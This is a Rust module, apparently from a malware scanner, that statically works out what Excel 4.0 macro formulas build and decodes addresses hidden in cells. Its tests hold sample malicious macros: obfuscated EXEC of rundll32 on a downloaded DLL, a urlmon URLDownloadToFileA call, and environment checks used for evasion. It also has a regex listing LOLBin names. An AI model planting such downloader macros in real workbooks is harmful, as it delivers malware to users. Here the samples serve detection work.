//! Works out what the cells of a workbook hold once its macros have run, without running
//! them.
//!
//! An Excel 4.0 macro seldom holds its command as it is. It joins it from single characters,
//! takes pieces of it from other cells, and writes the formulas that do the work into the
//! sheet while it runs. Here the cells of all sheets are gathered, the formulas of the macro
//! sheets are worked out as far as that can be done from the file alone, and what they build
//! is reported and searched. Nothing is run: a formula that asks for the time, the window or
//! a file has no result, and what depends on it stays as it is written.
//!
//! Also undone here are the ways in which some families of malicious workbooks keep their
//! addresses in the cells of a sheet: as numbers that are character codes, as numbers that
//! say where the character of their row belongs, and as text that is shifted by the digits of
//! another text.

use crate::document::DocumentFeatures;
use crate::xlm::{self, Expr, Sheet, Value};
use regex::Regex;
use std::collections::{HashMap, HashSet};
use std::sync::OnceLock;

/// The most cells of one workbook that are kept.
const MOST_CELLS: usize = 400_000;
/// The most shared texts of one workbook that are kept.
const MOST_TEXTS: usize = 400_000;
/// The longest text that a formula may build.
const LONGEST_TEXT: usize = 1 << 16;
/// How many cells are followed one from the other to work out one formula.
const DEEPEST: usize = 16;
/// How many pieces of formulas are worked out for one workbook.
const MOST_STEPS: usize = 2_000_000;
/// How often the formulas are gone through, as a formula can build another that builds.
const PASSES: usize = 5;
/// The most formulas that are gone through, with those that are built.
const MOST_FORMULAS: usize = 100_000;
/// The most formulas whose result is reported.
const MOST_REPORTED: usize = 200;
/// The most texts that are reported as packed into the cells of one workbook.
const MOST_PACKED: usize = 10;
/// The shortest text that is taken as packed into cells.
const SHORTEST_PACKED: usize = 12;

/// A sheet, a row and a column, which start at 0.
type Place = (usize, u32, u32);

#[derive(Default)]
struct Cell {
    formula: Option<Expr>,
    value: Option<Value>,
    /// What a macro wrote into the cell.
    written: Option<Value>,
}

struct Page {
    /// How the sheet is called in the report.
    label: String,
    /// Its name in the workbook, in small letters. Empty if it is not known.
    name: String,
    is_macro: bool,
    /// Whether its cells are reported as `R1C1` and not as `A1`.
    numbered: bool,
}

/// What a formula does to the workbook when it runs.
enum Write {
    Cell(Place, Value),
    Name(String, Value),
}

/// The cells of a workbook.
#[derive(Default)]
pub struct Book {
    pages: Vec<Page>,
    cells: HashMap<Place, Cell>,
    /// The texts that cells share, and the cells that hold one of them by its number.
    texts: Vec<String>,
    sharing: Vec<(Place, usize)>,
    /// The defined names in the order of the workbook, and what they stand for.
    names: Vec<(String, Option<Expr>)>,
    /// The names that a macro sets while it runs.
    set: HashMap<String, Value>,
    /// The sheets in the order of the workbook: the name and the id of the relationship.
    listed: Vec<(String, String)>,
    /// The relationships of the workbook: the id and the part.
    related: Vec<(String, String)>,
    /// For each link to a sheet its number in the order of the workbook.
    links: Vec<usize>,
    full: bool,
    steps: std::cell::Cell<usize>,
}

fn number_of(value: &Value) -> Option<f64> {
    match value {
        Value::Number(number) => Some(*number),
        Value::Bool(value) => Some(*value as u8 as f64),
        Value::Text(text) if text.trim().is_empty() => Some(0.0),
        Value::Text(text) => text.trim().parse().ok(),
    }
}

fn text_of(value: &Value) -> String {
    match value {
        Value::Number(number) => xlm::number_text(*number),
        Value::Text(text) => text.clone(),
        Value::Bool(true) => "TRUE".into(),
        Value::Bool(false) => "FALSE".into(),
    }
}

fn truth_of(value: &Value) -> Option<bool> {
    match value {
        Value::Bool(value) => Some(*value),
        Value::Number(number) => Some(*number != 0.0),
        Value::Text(text) if text.eq_ignore_ascii_case("true") => Some(true),
        Value::Text(text) if text.eq_ignore_ascii_case("false") => Some(false),
        Value::Text(_) => None,
    }
}

/// The texts that stand in a formula as they are.
fn texts_in<'a>(formula: &'a Expr, found: &mut Vec<&'a str>) {
    match formula {
        Expr::Value(Value::Text(text)) => found.push(text),
        Expr::Unary(_, inner) => texts_in(inner, found),
        Expr::Binary(_, left, right) => {
            texts_in(left, found);
            texts_in(right, found);
        }
        Expr::Join(pieces) | Expr::Call(_, pieces) => {
            pieces.iter().for_each(|piece| texts_in(piece, found))
        }
        _ => {}
    }
}

/// Whether a text that came out of numbers is an address or a command. Numbers are in
/// every workbook, and any run of them gives some text.
fn telling(text: &str) -> bool {
    static WORDS: OnceLock<Regex> = OnceLock::new();
    WORDS
        .get_or_init(|| {
            Regex::new(r"(?i)https?://|powershell|mshta|rundll32|regsvr32|wscript|cscript|cmd(\.exe)? /|urlmon")
                .expect("a fixed pattern")
        })
        .is_match(text)
}

/// Whether a text names hosts with paths, as a list of addresses without their start does.
fn names_hosts(text: &str) -> bool {
    static HOSTS: OnceLock<Regex> = OnceLock::new();
    HOSTS
        .get_or_init(|| {
            Regex::new(r"(?i)\b[a-z0-9][a-z0-9-]{2,}(\.[a-z0-9-]+)*\.[a-z]{2,10}(:\d+)?/[a-z0-9_\-./?=&%]{4,}")
                .expect("a fixed pattern")
        })
        .is_match(text)
}

impl Book {
    /// The number of the sheet with this label. A sheet that is not known yet is added.
    /// `name` is its name in the workbook, if the file says it where the sheet is.
    pub fn sheet(&mut self, label: &str, name: &str, is_macro: bool, numbered: bool) -> usize {
        if let Some(known) = self.pages.iter().position(|page| page.label == label) {
            return known;
        }
        self.pages.push(Page {
            label: label.to_string(),
            name: name.to_lowercase(),
            is_macro,
            numbered,
        });
        self.pages.len() - 1
    }

    fn cell(&mut self, place: Place) -> Option<&mut Cell> {
        if self.cells.len() >= MOST_CELLS && !self.cells.contains_key(&place) {
            self.full = true;
            return None;
        }
        Some(self.cells.entry(place).or_default())
    }

    /// Notes the value of a cell.
    pub fn value(&mut self, place: Place, value: Value) {
        if let Some(cell) = self.cell(place) {
            cell.value = Some(value);
        }
    }

    /// Notes the formula of a cell.
    pub fn formula(&mut self, place: Place, formula: Expr) {
        if let Some(cell) = self.cell(place) {
            cell.formula = Some(formula);
        }
    }

    /// Notes that a cell holds the shared text with this number.
    pub fn shares(&mut self, place: Place, number: usize) {
        if self.sharing.len() < MOST_CELLS {
            self.sharing.push((place, number));
        }
    }

    /// Adds a text to those that cells share.
    pub fn text(&mut self, text: String) {
        if self.texts.len() < MOST_TEXTS {
            self.texts.push(text.chars().take(LONGEST_TEXT).collect());
        }
    }

    /// Adds a defined name, and what it stands for if that is known.
    pub fn name(&mut self, name: &str, meaning: Option<Expr>) {
        self.names.push((name.to_lowercase(), meaning));
    }

    /// Adds a sheet to the list of the workbook, with the id of its relationship if it
    /// has one.
    pub fn list(&mut self, name: &str, id: &str) {
        self.listed.push((name.to_lowercase(), id.to_string()));
    }

    /// Notes which part a relationship of the workbook points to.
    pub fn relate(&mut self, id: &str, part: &str) {
        self.related.push((id.to_string(), part.to_lowercase()));
    }

    /// Adds a link to a sheet, by the number of the sheet in the list of the workbook.
    pub fn link(&mut self, sheet: usize) {
        self.links.push(sheet);
    }

    /// How a cell is called in the report.
    fn place(&self, place: Place) -> String {
        let page = &self.pages[place.0];
        match page.numbered {
            true => format!("{} R{}C{}", page.label, place.1 + 1, place.2 + 1),
            false => format!("{} {}{}", page.label, xlm::column(place.2), place.1 + 1),
        }
    }

    /// The sheet that a reference names, seen from the sheet `here`.
    fn page_of(&self, sheet: &Sheet, here: usize) -> Option<usize> {
        let name = match sheet {
            Sheet::Same => return Some(here),
            Sheet::Named(name) => name.to_lowercase(),
            Sheet::Linked(link) => self.listed.get(*self.links.get(*link)?)?.0.clone(),
        };
        self.pages
            .iter()
            .position(|page| !page.name.is_empty() && page.name == name)
    }

    /// The value of a cell: what its formula gives, or else what the file says it held
    /// when it was saved. A cell that is not there is empty.
    fn cell_value(&self, place: Place, depth: usize) -> Option<Value> {
        let Some(cell) = self.cells.get(&place) else {
            return Some(Value::Text(String::new()));
        };
        if depth >= DEEPEST {
            return None;
        }
        cell.formula
            .as_ref()
            .and_then(|formula| self.eval(formula, place.0, depth + 1))
            .or(cell.value.clone())
    }

    /// What a formula gives, if that can be told from the file. `here` is the sheet it is in.
    fn eval(&self, formula: &Expr, here: usize, depth: usize) -> Option<Value> {
        self.steps.set(self.steps.get() + 1);
        if self.steps.get() > MOST_STEPS {
            return None;
        }
        let number = |piece: &Expr| self.eval(piece, here, depth).as_ref().and_then(number_of);
        let text = |piece: &Expr| self.eval(piece, here, depth).as_ref().map(text_of);
        match formula {
            Expr::Value(value) => Some(value.clone()),
            Expr::Missing | Expr::Unknown => None,
            Expr::Cell { sheet, row, column } => {
                self.cell_value((self.page_of(sheet, here)?, *row, *column), depth)
            }
            Expr::Name(name) => self.named(&name.to_lowercase(), here, depth),
            Expr::Defined(number) => {
                let name = &self.names.get(number.checked_sub(1)?)?.0;
                self.named(name, here, depth)
            }
            Expr::Unary(sign, inner) => {
                let inner = number(inner)?;
                Some(Value::Number(match sign {
                    '-' => -inner,
                    '%' => inner / 100.0,
                    _ => inner,
                }))
            }
            Expr::Binary(sign, left, right) => {
                let (left, right) = (
                    self.eval(left, here, depth)?,
                    self.eval(right, here, depth)?,
                );
                let numbers = number_of(&left).zip(number_of(&right));
                // Two texts are compared as texts, all else as numbers
                let order = match (&left, &right) {
                    (Value::Text(left), Value::Text(right)) => {
                        Some(left.to_lowercase().cmp(&right.to_lowercase()))
                    }
                    _ => numbers.and_then(|(left, right)| left.partial_cmp(&right)),
                };
                Some(match *sign {
                    "+" => Value::Number(numbers?.0 + numbers?.1),
                    "-" => Value::Number(numbers?.0 - numbers?.1),
                    "*" => Value::Number(numbers?.0 * numbers?.1),
                    "/" if numbers?.1 != 0.0 => Value::Number(numbers?.0 / numbers?.1),
                    "^" => Value::Number(numbers?.0.powf(numbers?.1)),
                    "=" => Value::Bool(order?.is_eq()),
                    "<>" => Value::Bool(order?.is_ne()),
                    "<" => Value::Bool(order?.is_lt()),
                    "<=" => Value::Bool(order?.is_le()),
                    ">" => Value::Bool(order?.is_gt()),
                    ">=" => Value::Bool(order?.is_ge()),
                    _ => return None,
                })
            }
            Expr::Join(pieces) => {
                let mut whole = String::new();
                for piece in pieces {
                    whole.push_str(&text(piece)?);
                    if whole.len() > LONGEST_TEXT {
                        return None;
                    }
                }
                Some(Value::Text(whole))
            }
            Expr::Call(name, arguments) => {
                let argument =
                    |at: usize| arguments.get(at).filter(|piece| **piece != Expr::Missing);
                let first_number = || number(argument(0)?);
                let first_text = || text(argument(0)?);
                // A count of characters, which is 1 if it is left out
                let count = |at: usize| match argument(at) {
                    Some(piece) => number(piece)
                        .filter(|count| *count >= 0.0)
                        .map(|count| count as usize),
                    None => Some(1),
                };
                Some(match name.as_str() {
                    "CHAR" | "UNICHAR" => {
                        let code = first_number()? as u32;
                        let most = if name == "CHAR" { 255 } else { 0x10ffff };
                        Value::Text(
                            char::from_u32(code)
                                .filter(|_| (1..=most).contains(&code))?
                                .into(),
                        )
                    }
                    "CODE" | "UNICODE" => {
                        Value::Number(first_text()?.chars().next()? as u32 as f64)
                    }
                    "MID" => {
                        let start = (number(argument(1)?)? as usize).checked_sub(1)?;
                        Value::Text(first_text()?.chars().skip(start).take(count(2)?).collect())
                    }
                    "LEFT" => Value::Text(first_text()?.chars().take(count(1)?).collect()),
                    "RIGHT" => {
                        let whole: Vec<char> = first_text()?.chars().collect();
                        let from = whole.len().saturating_sub(count(1)?);
                        Value::Text(whole[from..].iter().collect())
                    }
                    "LEN" => Value::Number(first_text()?.chars().count() as f64),
                    "UPPER" => Value::Text(first_text()?.to_uppercase()),
                    "LOWER" => Value::Text(first_text()?.to_lowercase()),
                    "TRIM" => Value::Text(
                        first_text()?
                            .split(' ')
                            .filter(|word| !word.is_empty())
                            .collect::<Vec<_>>()
                            .join(" "),
                    ),
                    "T" => match self.eval(argument(0)?, here, depth)? {
                        Value::Text(text) => Value::Text(text),
                        _ => Value::Text(String::new()),
                    },
                    "N" | "VALUE" => Value::Number(first_number()?),
                    "INT" => Value::Number(first_number()?.floor()),
                    "ABS" => Value::Number(first_number()?.abs()),
                    "ROUND" => {
                        let scale = 10f64.powi(number(argument(1)?)? as i32);
                        Value::Number((first_number()? * scale).round() / scale)
                    }
                    "MOD" => {
                        let (value, by) = (first_number()?, number(argument(1)?)?);
                        Value::Number((by != 0.0).then(|| value - by * (value / by).floor())?)
                    }
                    "SUM" => {
                        let mut sum = 0.0;
                        for piece in arguments {
                            sum += number(piece)?;
                        }
                        Value::Number(sum)
                    }
                    "CONCATENATE" => return self.eval(&Expr::Join(arguments.clone()), here, depth),
                    "REPT" => {
                        let (piece, times) = (first_text()?, number(argument(1)?)? as usize);
                        Value::Text(
                            (piece.len().checked_mul(times)? <= LONGEST_TEXT)
                                .then(|| piece.repeat(times))?,
                        )
                    }
                    "SUBSTITUTE" if arguments.len() == 3 => {
                        let old = text(argument(1)?)?;
                        Value::Text(match old.is_empty() {
                            true => first_text()?,
                            false => first_text()?.replace(&old, &text(argument(2)?)?),
                        })
                    }
                    "REPLACE" => {
                        let whole: Vec<char> = first_text()?.chars().collect();
                        let start = (number(argument(1)?)? as usize)
                            .checked_sub(1)?
                            .min(whole.len());
                        let end = start.saturating_add(count(2)?).min(whole.len());
                        let mut replaced: String = whole[..start].iter().collect();
                        replaced.push_str(&text(argument(3)?)?);
                        replaced.extend(&whole[end..]);
                        Value::Text(replaced)
                    }
                    "TRUE" => Value::Bool(true),
                    "FALSE" => Value::Bool(false),
                    "NOT" => Value::Bool(!truth_of(&self.eval(argument(0)?, here, depth)?)?),
                    "IF" => {
                        let chosen = match truth_of(&self.eval(argument(0)?, here, depth)?)? {
                            true => 1,
                            false => 2,
                        };
                        return self.eval(argument(chosen)?, here, depth);
                    }
                    _ => return None,
                })
            }
        }
    }

    /// The value of a name: what a macro set it to, or what the workbook says it stands for.
    fn named(&self, name: &str, here: usize, depth: usize) -> Option<Value> {
        if let Some(value) = self.set.get(name) {
            return Some(value.clone());
        }
        if depth >= DEEPEST {
            return None;
        }
        let meaning = self
            .names
            .iter()
            .find(|known| known.0 == name)?
            .1
            .as_ref()?;
        self.eval(meaning, here, depth + 1)
    }

    /// The cell that a formula writes to.
    fn target(&self, piece: Option<&Expr>, here: usize) -> Option<Place> {
        match piece? {
            Expr::Cell { sheet, row, column } => Some((self.page_of(sheet, here)?, *row, *column)),
            _ => None,
        }
    }

    /// What a formula writes when it runs: `FORMULA` and its kin put a text or a formula
    /// into a cell, `SET.VALUE` a value, and `SET.NAME` gives a name to a value.
    fn effects(&self, formula: &Expr, here: usize, writes: &mut Vec<Write>) {
        match formula {
            Expr::Unary(_, inner) => self.effects(inner, here, writes),
            Expr::Binary(_, left, right) => {
                self.effects(left, here, writes);
                self.effects(right, here, writes);
            }
            Expr::Join(pieces) => pieces
                .iter()
                .for_each(|piece| self.effects(piece, here, writes)),
            Expr::Call(name, arguments) => {
                let value = |at: usize| {
                    arguments
                        .get(at)
                        .and_then(|piece| self.eval(piece, here, 0))
                };
                match name.as_str() {
                    "FORMULA" | "FORMULA.FILL" | "FORMULA.ARRAY" => {
                        if let (Some(value), Some(place)) =
                            (value(0), self.target(arguments.get(1), here))
                        {
                            writes.push(Write::Cell(place, value));
                        }
                    }
                    "SET.VALUE" => {
                        if let (Some(place), Some(value)) =
                            (self.target(arguments.first(), here), value(1))
                        {
                            writes.push(Write::Cell(place, value));
                        }
                    }
                    "SET.NAME" => {
                        if let (Some(Value::Text(name)), Some(value)) = (value(0), value(1)) {
                            writes.push(Write::Name(name.to_lowercase(), value));
                        }
                    }
                    _ => {}
                }
                arguments
                    .iter()
                    .for_each(|piece| self.effects(piece, here, writes));
            }
            _ => {}
        }
    }

    /// A formula with every piece that can be worked out put in as its value. The cells
    /// that a function writes to or goes to stay as they are.
    fn resolved(&self, formula: &Expr, here: usize) -> Expr {
        let value = self.eval(formula, here, 0);
        match formula {
            Expr::Value(_) | Expr::Missing | Expr::Unknown => formula.clone(),
            // A cell alone is put in only if it holds text: `GOTO(B5)` is to stay readable
            Expr::Cell { .. } | Expr::Name(_) | Expr::Defined(_) => match value {
                Some(Value::Text(text)) if !text.is_empty() => Expr::Value(Value::Text(text)),
                _ => formula.clone(),
            },
            _ if value.is_some() => Expr::Value(value.expect("checked")),
            Expr::Unary(sign, inner) => Expr::Unary(*sign, Box::new(self.resolved(inner, here))),
            Expr::Binary(sign, left, right) => Expr::Binary(
                sign,
                Box::new(self.resolved(left, here)),
                Box::new(self.resolved(right, here)),
            ),
            Expr::Join(pieces) => {
                // Texts that are now side by side become one
                let mut joined: Vec<Expr> = Vec::new();
                for piece in pieces {
                    match (joined.last_mut(), self.resolved(piece, here)) {
                        (
                            Some(Expr::Value(Value::Text(before))),
                            Expr::Value(Value::Text(text)),
                        ) => before.push_str(&text),
                        (_, piece) => joined.push(piece),
                    }
                }
                Expr::Join(joined)
            }
            Expr::Call(name, arguments) => {
                let kept = |at: usize| match name.as_str() {
                    "FORMULA" | "FORMULA.FILL" | "FORMULA.ARRAY" => at == 1,
                    "SET.VALUE" => at == 0,
                    "GOTO" | "RUN" | "SELECT" | "ACTIVATE" => true,
                    _ => false,
                };
                let arguments = arguments
                    .iter()
                    .enumerate()
                    .map(|(at, piece)| match kept(at) {
                        true => piece.clone(),
                        false => self.resolved(piece, here),
                    });
                Expr::Call(name.clone(), arguments.collect())
            }
        }
    }

    /// Notes what `GET.WORKSPACE` is asked for in a formula.
    fn questions(features: &mut DocumentFeatures, label: &str, formula: &Expr) {
        match formula {
            Expr::Unary(_, inner) => Self::questions(features, label, inner),
            Expr::Binary(_, left, right) => {
                Self::questions(features, label, left);
                Self::questions(features, label, right);
            }
            Expr::Join(pieces) => pieces
                .iter()
                .for_each(|piece| Self::questions(features, label, piece)),
            Expr::Call(name, arguments) => {
                if let ("GET.WORKSPACE", Some(Expr::Value(Value::Number(number)))) =
                    (name.as_str(), arguments.first())
                {
                    if let Some(asked) = xlm::asked(*number) {
                        features.found(
                            "xlm_checks_environment",
                            "An Excel 4.0 macro asks about the system it runs on, as macros do to hide from analysis",
                            2,
                            &format!("{label}: GET.WORKSPACE({}) asks for {asked}", xlm::number_text(*number)),
                        );
                    }
                }
                arguments
                    .iter()
                    .for_each(|piece| Self::questions(features, label, piece));
            }
            _ => {}
        }
    }

    /// Goes through the formulas of the macro sheets down each column, as Excel runs them,
    /// notes what they write, and reports the formulas that say more once their pieces are
    /// worked out.
    fn run(&mut self, features: &mut DocumentFeatures) {
        let mut order: Vec<Place> = self
            .cells
            .iter()
            .filter(|(place, cell)| cell.formula.is_some() && self.pages[place.0].is_macro)
            .map(|(place, _)| *place)
            .collect();
        if order.is_empty() {
            return;
        }
        order.sort_by_key(|place| (place.0, place.2, place.1));
        let mut known: HashSet<Place> = order.iter().copied().collect();
        // The cells that were written to, and the formula that did it
        let mut built: HashMap<Place, Place> = HashMap::new();
        for _ in 0..PASSES {
            let mut changed = false;
            let mut at = 0;
            while at < order.len() {
                let place = order[at];
                at += 1;
                let Some(formula) = self.cells.get(&place).and_then(|cell| cell.formula.clone())
                else {
                    continue;
                };
                let mut writes = Vec::new();
                self.effects(&formula, place.0, &mut writes);
                for write in writes {
                    match write {
                        Write::Name(name, value) => {
                            if self.set.get(&name) != Some(&value) {
                                self.set.insert(name, value);
                                changed = true;
                            }
                        }
                        Write::Cell(target, value) => {
                            let Some(cell) = self.cell(target) else {
                                continue;
                            };
                            if cell.written.as_ref() == Some(&value) {
                                continue;
                            }
                            // A text that starts with `=` is a formula
                            let formula = match &value {
                                Value::Text(text) if text.starts_with('=') => {
                                    xlm::parse(text, Some((target.1, target.2)))
                                }
                                _ => None,
                            };
                            let is_formula = formula.is_some();
                            cell.value = (!is_formula).then(|| value.clone());
                            cell.formula = formula;
                            cell.written = Some(value);
                            changed = true;
                            built.insert(target, place);
                            if is_formula && order.len() < MOST_FORMULAS && known.insert(target) {
                                order.push(target);
                            }
                        }
                    }
                }
            }
            if !changed {
                break;
            }
        }

        let mut reported: Vec<(String, String)> = Vec::new();
        for place in &order {
            let Some(formula) = self.cells.get(place).and_then(|cell| cell.formula.as_ref()) else {
                continue;
            };
            let label = self.place(*place);
            Self::questions(features, &label, formula);
            let resolved = self.resolved(formula, place.0);
            let label = match built.get(place) {
                Some(by) => format!("{label}, written by {}", self.place(*by)),
                None => {
                    // Reported is a formula in which text shows that was not there before
                    let (mut before, mut after) = (Vec::new(), Vec::new());
                    texts_in(formula, &mut before);
                    texts_in(&resolved, &mut after);
                    if !after
                        .iter()
                        .any(|text| text.chars().count() >= 4 && !before.contains(text))
                    {
                        continue;
                    }
                    label
                }
            };
            if reported.len() < MOST_REPORTED {
                reported.push((label, xlm::show(&resolved)));
            }
        }
        if self.steps.get() > MOST_STEPS {
            features.analysis_notes.push(
                "the formulas of the Excel 4.0 macros build more than was worked out: the rest stays as it is written".into(),
            );
        }
        if reported.is_empty() {
            return;
        }
        let whole: Vec<&str> = reported.iter().map(|(_, shown)| shown.as_str()).collect();
        crate::decode::worked_out(features, whole.join("\n"), "Excel 4.0 formulas");
        for (label, shown) in &reported {
            features.found(
                "xlm_worked_out",
                "What an Excel 4.0 macro builds while it runs was worked out from its cells",
                0,
                &format!("{label}: {shown}"),
            );
            xlm::text_formula(features, label, shown);
        }
    }

    /// Looks for text that is packed into the cells of a sheet.
    fn packed(&self, features: &mut DocumentFeatures) {
        let mut found: Vec<(String, &str, String)> = Vec::new();
        for (index, page) in self.pages.iter().enumerate() {
            let mut cells: Vec<(u32, u32, &Value)> = self
                .cells
                .iter()
                .filter(|(place, _)| place.0 == index)
                .filter_map(|(place, cell)| Some((place.1, place.2, cell.value.as_ref()?)))
                .collect();
            if cells.len() < 2 {
                continue;
            }
            cells.sort_by_key(|cell| (cell.0, cell.1));
            let whole = |value: &Value| match value {
                Value::Number(number) if number.fract() == 0.0 && *number >= 0.0 => {
                    Some(*number as u64)
                }
                _ => None,
            };

            // Numbers that are character codes, along the rows and down the columns
            let mut down = cells.clone();
            down.sort_by_key(|cell| (cell.1, cell.0));
            for cells in [&cells, &down] {
                let mut run = String::new();
                let mut runs = Vec::new();
                for (_, _, value) in cells.iter() {
                    if let Value::Number(_) = value {
                        match whole(value) {
                            Some(code @ (9 | 10 | 13 | 32..=126)) => run.push(code as u8 as char),
                            _ => runs.push(std::mem::take(&mut run)),
                        }
                    }
                }
                runs.push(run);
                for run in runs {
                    if run.len() >= SHORTEST_PACKED && telling(&run) {
                        found.push((page.label.clone(), "numbers in cells", run));
                    }
                }
            }

            // Numbers that say where the character belongs whose code is the number of
            // their row
            let mut places: Vec<(u64, u32)> = cells
                .iter()
                .filter_map(|(row, _, value)| Some((whole(value)?, *row + 1)))
                .collect();
            places.sort();
            let first = places.first().map_or(0, |place| place.0);
            let in_order = first <= 1
                && places.len() >= SHORTEST_PACKED
                && places
                    .iter()
                    .enumerate()
                    .all(|(at, place)| place.0 == first + at as u64)
                && places.iter().all(|place| (32..=126).contains(&place.1));
            if in_order {
                let text: String = places.iter().map(|place| place.1 as u8 as char).collect();
                if telling(&text) {
                    found.push((page.label.clone(), "the rows of numbered cells", text));
                }
            }

            // A text whose letters are shifted by the digits of another text
            let texts: Vec<&str> = cells
                .iter()
                .filter_map(|(_, _, value)| match value {
                    Value::Text(text) if (16..=LONGEST_TEXT).contains(&text.len()) => {
                        Some(text.as_str())
                    }
                    _ => None,
                })
                .collect();
            let is_digits = |text: &str| text.bytes().all(|byte| byte.is_ascii_digit());
            for digits in texts.iter().filter(|text| is_digits(text)).take(8) {
                for text in texts.iter().filter(|text| !is_digits(text)).take(200) {
                    if text.chars().count() > digits.len() {
                        continue;
                    }
                    let shifted: Option<String> = text
                        .chars()
                        .zip(digits.bytes())
                        .map(|(letter, digit)| {
                            char::from_u32(letter as u32 + (digit - b'0') as u32)
                                .filter(|shifted| (' '..='~').contains(shifted))
                        })
                        .collect();
                    if let Some(shifted) = shifted.filter(|text| telling(text) || names_hosts(text))
                    {
                        found.push((page.label.clone(), "letters shifted by digits", shifted));
                    }
                }
            }
        }
        found.dedup_by(|next, before| next.2 == before.2);
        for (label, how, text) in found.into_iter().take(MOST_PACKED) {
            let shown: String = text.chars().take(120).collect();
            features.found(
                "cell_packed_text",
                "Text is packed into the cells of a sheet, as numbers or as shifted letters",
                3,
                &format!("{label}: {how}: {shown}"),
            );
            crate::decode::worked_out(features, text, how);
        }
    }

    /// Works out what the workbook builds and reports it. To be called when all its parts
    /// are read.
    pub fn finish(mut self, features: &mut DocumentFeatures) {
        if self.cells.is_empty() && self.sharing.is_empty() {
            return;
        }
        for (place, number) in std::mem::take(&mut self.sharing) {
            if let Some(text) = self.texts.get(number).cloned() {
                self.value(place, Value::Text(text));
            }
        }
        // The parts get the names of their sheets
        for (name, id) in &self.listed {
            let Some((_, part)) = self.related.iter().find(|related| related.0 == *id) else {
                continue;
            };
            let part = part.trim_start_matches('/');
            for page in self.pages.iter_mut().filter(|page| page.name.is_empty()) {
                if page.label.to_lowercase().ends_with(part) {
                    page.name = name.clone();
                }
            }
        }
        if self.full {
            features.analysis_notes.push(format!(
                "the workbook has more than {MOST_CELLS} cells: the rest was not kept"
            ));
        }
        self.run(features);
        self.packed(features);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    type Cells<'a> = &'a [(&'a str, &'a str)];

    /// A workbook from its sheets: the name of each, whether it is a macro sheet, and its
    /// cells. What starts with `=` is a formula, what is a number a number, all else text.
    fn book(sheets: &[(&str, bool, Cells)]) -> Book {
        let mut book = Book::default();
        for (name, is_macro, cells) in sheets {
            let page = book.sheet(name, name, *is_macro, false);
            for (at, content) in cells.iter() {
                let (row, column) = xlm::cell_at(at, None).expect("a cell");
                let place = (page, row, column);
                match (content.strip_prefix('='), content.parse::<f64>()) {
                    (Some(formula), _) => book.formula(
                        place,
                        xlm::parse(formula, Some((row, column))).expect("a formula"),
                    ),
                    (None, Ok(number)) => book.value(place, Value::Number(number)),
                    (None, Err(_)) => book.value(place, Value::Text(content.to_string())),
                }
            }
        }
        book
    }

    fn examined(book: Book) -> DocumentFeatures {
        let mut features = DocumentFeatures::default();
        book.finish(&mut features);
        features
    }

    fn evidence<'a>(features: &'a DocumentFeatures, id: &str) -> Vec<&'a str> {
        features
            .indicators
            .iter()
            .filter(|indicator| indicator.id == id)
            .flat_map(|indicator| indicator.evidence.iter().map(String::as_str))
            .collect()
    }

    #[test]
    fn text_that_is_joined_from_cells_is_worked_out() {
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=CHAR(104)&CHAR(116)&CHAR(116)&CHAR(112)"),
                ("A2", "=A1&\"://198.51.100.7/\"&MID(C1,3,1)&LOWER(\".DLL\")"),
                ("A3", "=EXEC(\"rundll32 \"&A2)"),
                ("A4", "=IF(1+1=2,HALT(),GOTO(A1))"),
                ("C1", "xxa"),
            ],
        )]));
        assert_eq!(
            evidence(&features, "xlm_worked_out"),
            [
                "Macro1 A1: \"http\"",
                "Macro1 A2: \"http://198.51.100.7/a.dll\"",
                "Macro1 A3: EXEC(\"rundll32 http://198.51.100.7/a.dll\")",
            ]
        );
        assert_eq!(
            evidence(&features, "xlm_runs_program"),
            ["Macro1 A3: EXEC(\"rundll32 http://198.51.100.7/a.dll\")"]
        );
        assert_eq!(
            evidence(&features, "hidden_url"),
            ["Excel 4.0 formulas: http://198.51.100.7/a.dll"]
        );
        assert_eq!(features.decoded.len(), 1);
        assert_eq!(features.decoded[0].chain, "Excel 4.0 formulas");
    }

    #[test]
    fn formulas_that_a_macro_writes_are_read() {
        // The formula in A2 writes one into B1, which writes one into B2. The name is set
        // while the macro runs, and the cell R1C3 is named by its row and column
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=SET.NAME(\"where\",\"c:\\a.dll\")"),
                ("A2", "=FORMULA.FILL(\"=FORMULA(\"\"=CALL(\"\"\"\"urlmon\"\"\"\",\"\"\"\"URLDownloadToFileA\"\"\"\",\"\"\"\"JJCCJJ\"\"\"\",0,R1C3,where,0,0)\"\",R[1]C)\",B1)"),
                ("A3", "=SET.VALUE(C1,\"https://example.test/\"&CHAR(97))"),
                ("C1", "nothing yet"),
            ],
        )]));
        let worked = evidence(&features, "xlm_worked_out");
        assert!(worked.contains(
            &"Macro1 B2, written by Macro1 B1: CALL(\"urlmon\",\"URLDownloadToFileA\",\"JJCCJJ\",0,\"https://example.test/a\",\"c:\\a.dll\",0,0)"
        ), "{worked:?}");
        assert!(features.has("xlm_runs_program"));
        assert!(features.text.contains("https://example.test/a"));
    }

    #[test]
    fn cells_of_other_sheets_and_names_are_followed() {
        let mut book = book(&[
            ("Data", false, &[("B2", "cmd /c "), ("B3", "calc")]),
            (
                "Macro1",
                true,
                &[("A1", "=EXEC(Data!B2&'data'!$B$3&tail&linked)")],
            ),
        ]);
        book.name("tail", xlm::parse("Data!B4", None));
        book.name(
            "linked",
            Some(Expr::Cell {
                sheet: Sheet::Linked(0),
                row: 4,
                column: 1,
            }),
        );
        book.list("Macro1", "");
        book.list("Data", "");
        book.link(1);
        // The cells of the data sheet hold shared texts
        let data = book.sheet("Data", "", false, false);
        book.shares((data, 3, 1), 1);
        book.shares((data, 4, 1), 0);
        book.text(".exe".into());
        book.text(" /a".into());
        assert_eq!(
            evidence(&examined(book), "xlm_worked_out"),
            ["Macro1 A1: EXEC(\"cmd /c calc /a.exe\")"]
        );
    }

    #[test]
    fn what_is_asked_about_the_system_is_said() {
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=IF(GET.WORKSPACE(13)<770,CLOSE(FALSE),)"),
                ("A2", "=IF(GET.WORKSPACE(19),,CLOSE(TRUE))"),
                ("A3", "=GET.WORKSPACE(99)+NOW()"),
            ],
        )]));
        assert_eq!(
            evidence(&features, "xlm_checks_environment"),
            [
                "Macro1 A1: GET.WORKSPACE(13) asks for the width of the window",
                "Macro1 A2: GET.WORKSPACE(19) asks for whether there is a mouse",
            ]
        );
        assert!(!features.has("xlm_worked_out"));
    }

    #[test]
    fn text_that_is_packed_into_cells_is_unpacked() {
        // Character codes down a column, among other numbers
